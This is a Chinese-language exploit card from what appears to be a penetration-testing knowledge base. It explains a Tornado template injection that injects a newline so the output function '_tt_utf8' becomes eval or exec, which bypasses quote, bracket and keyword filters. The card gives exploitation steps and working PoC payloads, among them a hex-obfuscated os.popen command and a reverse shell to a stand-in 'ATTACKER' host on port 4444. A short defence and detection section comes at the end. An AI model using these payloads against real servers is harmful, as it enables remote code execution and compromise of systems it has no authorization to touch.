---
id: web-python-ssti-tornado-template-statement-injection-tt-utf8
title: Tornado 模板语句注入 _tt_utf8=eval：在 {% raw %}/{{ }} 内用换行注入 Python 语句，把原样字符串交给 eval，绕引号/括号/关键字过滤
type: scenario
domain: web
path: web/python/ssti
technique: tornado-template-statement-injection-tt-utf8-eval
aliases:
- Tornado _tt_utf8
- _tt_utf8 = eval
- Tornado 模板源码注入
- '%0a 语句注入'
- Tornado 绕括号过滤
- Tornado 绕引号过滤
- 模板编译产物注入
tags:
- python
- ssti
- tornado
- waf-bypass
- blacklist-bypass
- code-injection
- template-compiler
cve: []
severity: high
confidence: medium
status: verified
created: '2026-11-14'
updated: '2026-11-14'
verification:
  verified_by: verifier-V755
  verified_at: '2026-11-14T12:31:00+08:00'
  notes: 已对照原文核对；_tt_utf8 语句注入机制在 Tornado 6.5.2 本地复现成功（hex 变体回显命令输出，request.body+exec 变体可执行代码），并补充注入点须先于其他表达式的位置约束；原文无执行截图
---

## 一句话结论

Tornado 会把模板编译成 Python 函数，`{{ expr }}`/`{% raw expr %}` 生成的代码用 `_tt_utf8(...)` 转换输出；由于指令内容允许跨行，攻击者可以用 `%0a`（换行）在指令里注入一条同缩进的 Python 语句 `_tt_utf8 = eval`，使随后对原样字符串的转换变成 `eval("...")` 执行代码，从而在引号/括号/关键字被过滤时仍能 RCE，最后再用 `_tt_utf8 = str` 恢复正常输出。

## 原理

- **模板 → Python**：Tornado 的 `Template` 把模板编译成 `_tt_execute()` 函数，表达式节点 `_Expression` 生成类似：
  ```python
  _tt_tmp = <expr>
  if isinstance(_tt_tmp, _tt_string_types): _tt_tmp = _tt_utf8(_tt_tmp)
  else: _tt_tmp = _tt_utf8(str(_tt_tmp))
  _tt_append(_tt_tmp)
  ```
  其中 `_tt_utf8` 是输出转换函数（默认 `escape.utf8`，autoescape 开启时会被包装）。
- **指令内容允许换行**：解析 `{% raw ... %}` 或 `{{ ... }}` 时，Tornado 只取 `%}`/`}}` 之前的内容并 `strip()`，内部换行会原样进入生成的 Python 代码。构造 `%0a` + 与函数体相同的 4 个空格，就能在 `_tt_tmp = <expr>` 之后插入一条同缩进语句，而不破坏语法。
- **把转换函数换成 eval**：注入 `_tt_utf8 = eval` 后，紧接着生成的 `_tt_utf8(_tt_tmp)` 就变成 `eval(<字符串>)`——原本只是“输出字符串”的操作变成“把字符串当 Python 代码执行”。第一个 payload 的字符串用十六进制转义写命令代码（`\x5f\x5f\x69...`），模板正文里不出现 `import`/`os`/`popen` 等关键字，绕过关键字黑名单；该场景假设引号未被禁。
- **恢复现场**：第二个指令 `{{'1'%0a    _tt_utf8 = str}}` 先把 `_tt_tmp='1'`，再执行 `_tt_utf8 = str`，最后转换时用的是 `str` 而不是 `eval`，使后续输出恢复正常，避免整页报错。
- **位置约束**：注入的赋值使 `_tt_utf8` 在整个生成函数内成为局部变量，因此在注入点之前的任何表达式节点（`{{ }}`/`{% raw %}`）都会先因引用未赋值的 `_tt_utf8` 抛 `UnboundLocalError`——payload 应放在模板最前面，先于其他表达式。
- **引号+括号都被禁的变体**：模板只写 `{%autoescape None%}{% raw request.body%0a    _tt_utf8=exec%}`——正文没有引号和括号；代码从 POST body 传入（`request.body` 为 bytes），`exec` 支持多行语句，适合执行反弹 shell；配 `autoescape None` 避免输出被转义。无回显时靠带外效果。
- **版本与缩进**：`_tt_utf8` 是 Tornado 模板编译器的内部变量（在 Tornado 6.x 源码中仍是该名称与代码形状）；若 template 被包在 `if`/`for` 等块内，生成代码缩进更深，`%0a` 后的空格数要相应调整。未实测时建议先在本地同版本 Tornado 验证。

## 触发条件

- 用户输入被作为 Tornado 模板源码渲染，且换行能进入模板（URL 中的 `%0a` 在渲染前被解码，或直接拼接模板源码）。
- WAF/黑名单过滤引号、括号或 `import`/`os`/`popen` 等关键字；但允许 `{}`、`%`、`_` 与换行。
- 目标 Tornado 版本的模板编译器仍使用 `_tt_utf8` 转换输出（Tornado 3.x–6.x 家族；需按目标版本确认缩进与变量名）。
- 授权测试/CTF 环境。

## 利用步骤

1. 确认 Tornado SSTI（`{{1+1}}` → 2；报错栈含 `tornado/template.py`）。
2. 准备命令代码的十六进制转义形式（如 `__import__('os').popen('ls').read()` 全部转成 `\x5f\x5f...`），避免关键字命中。
3. 发送第一个指令：`{% raw "<hex-escaped-code>"%0a    _tt_utf8 = eval%}`；`%0a` 需在模板解析前变成真实换行。
4. 紧跟第二个指令恢复：`{{'1'%0a    _tt_utf8 = str}}`，避免后续输出全部经过 eval 报错。
5. 若引号/括号被过滤：改为 `{%autoescape None%}{% raw request.body%0a    _tt_utf8=exec%}`，把完整 Python 代码放进 POST body；无回显时用反弹 shell 验证。
6. 若被包在块内导致缩进不匹配，按实际生成代码调整 `%0a` 后的空格数。

## PoC

```text
# 引号可用、关键字被过滤：字符串内全部十六进制转义，模板正文不含敏感词
{% raw "\x5f\x5f\x69\x6d\x70\x6f\x72\x74\x5f\x5f\x28\x27\x6f\x73\x27\x29\x2e\x70\x6f\x70\x65\x6e\x28\x27\x6c\x73\x27\x29\x2e\x72\x65\x61\x64\x28\x29"%0a    _tt_utf8 = eval%}{{'1'%0a    _tt_utf8 = str}}
```

```text
# 引号+括号都被禁：代码放 POST body，_tt_utf8 换成 exec（多行/反弹 shell）
{%autoescape None%}{% raw request.body%0a    _tt_utf8=exec%}
POST /?x=1 HTTP/1.1
...
__import__('os').system('bash -i >& /dev/tcp/ATTACKER/4444 0>&1')
```

说明：`%0a` 表示换行；在生成的 Python 里第二条语句必须与 `_tt_tmp = ...` 同缩进（顶层函数体 4 个空格）。两个 payload 分别对应“只过滤关键字/括号”和“连引号一起过滤”的场景；exec 变体执行完代码后 `_tt_utf8` 仍是 exec，模板尾部收尾时可能抛异常，不影响已执行的代码与反弹 shell。原文未附执行截图，使用前应在同版本 Tornado 本地验证。

## 变体与关联

- **不依赖 raw 的写法**：`{{"<hex-code>"%0a    _tt_utf8 = eval}}` 同样利用 `{{ }}` 指令内的换行注入；`{% raw %}` 只是省掉 autoescape 包装。
- **关键字过滤变体**：字符串可用 `\xNN`、`\uNNNN`、`chr()` 拼接；引号被禁时改走 `request.body`/`handler.get_argument` 取代码。
- **Tornado 基础注入**：`{% import os %}{{ os.system(...) }}` 见 [[web-python-ssti-tornado-import-os-system-rce]]。
- **上下文字符串来源**：`request.body`、`handler.get_argument` 等取参技巧见 [[web-python-ssti-tornado-handler-request-bypass-echo]]。
- **通用 WAF 拆分思路**：字符串拼接/等价语法见 [[web-generic-ssti-waf-string-concat-eq-globals-bypass]]。
- **边界**：换行被过滤、模板输入被限制为单行、或不使用 Tornado 原生模板编译器时该技巧不成立；不同版本编译器变量名/缩进可能变化。

## 检测与防御

- **代码层**：禁止用户输入进入模板源码；模板固定预编译，用户数据只作为变量；升级 Tornado 并审计所有 `render_string`/写文件后 `render` 的入口。
- **WAF/检测**：监控模板参数中的 `_tt_utf8`、`_tt_tmp`、`_tt_append`、`%0a`、换行 + `=` 赋值、`eval`/`exec` 赋值等编译器内部符号；关注十六进制转义长串与 `request.body`/`raw` 组合。
- **运行时**：最小权限、限制出网与文件读取；对模板渲染异常与子进程创建告警；使用真正隔离的执行环境而不是模板引擎本身。
- **测试侧提醒**：本卡为授权环境/CTF 方法，缩进与变量名需按目标 Tornado 版本/模板嵌套层级调整。
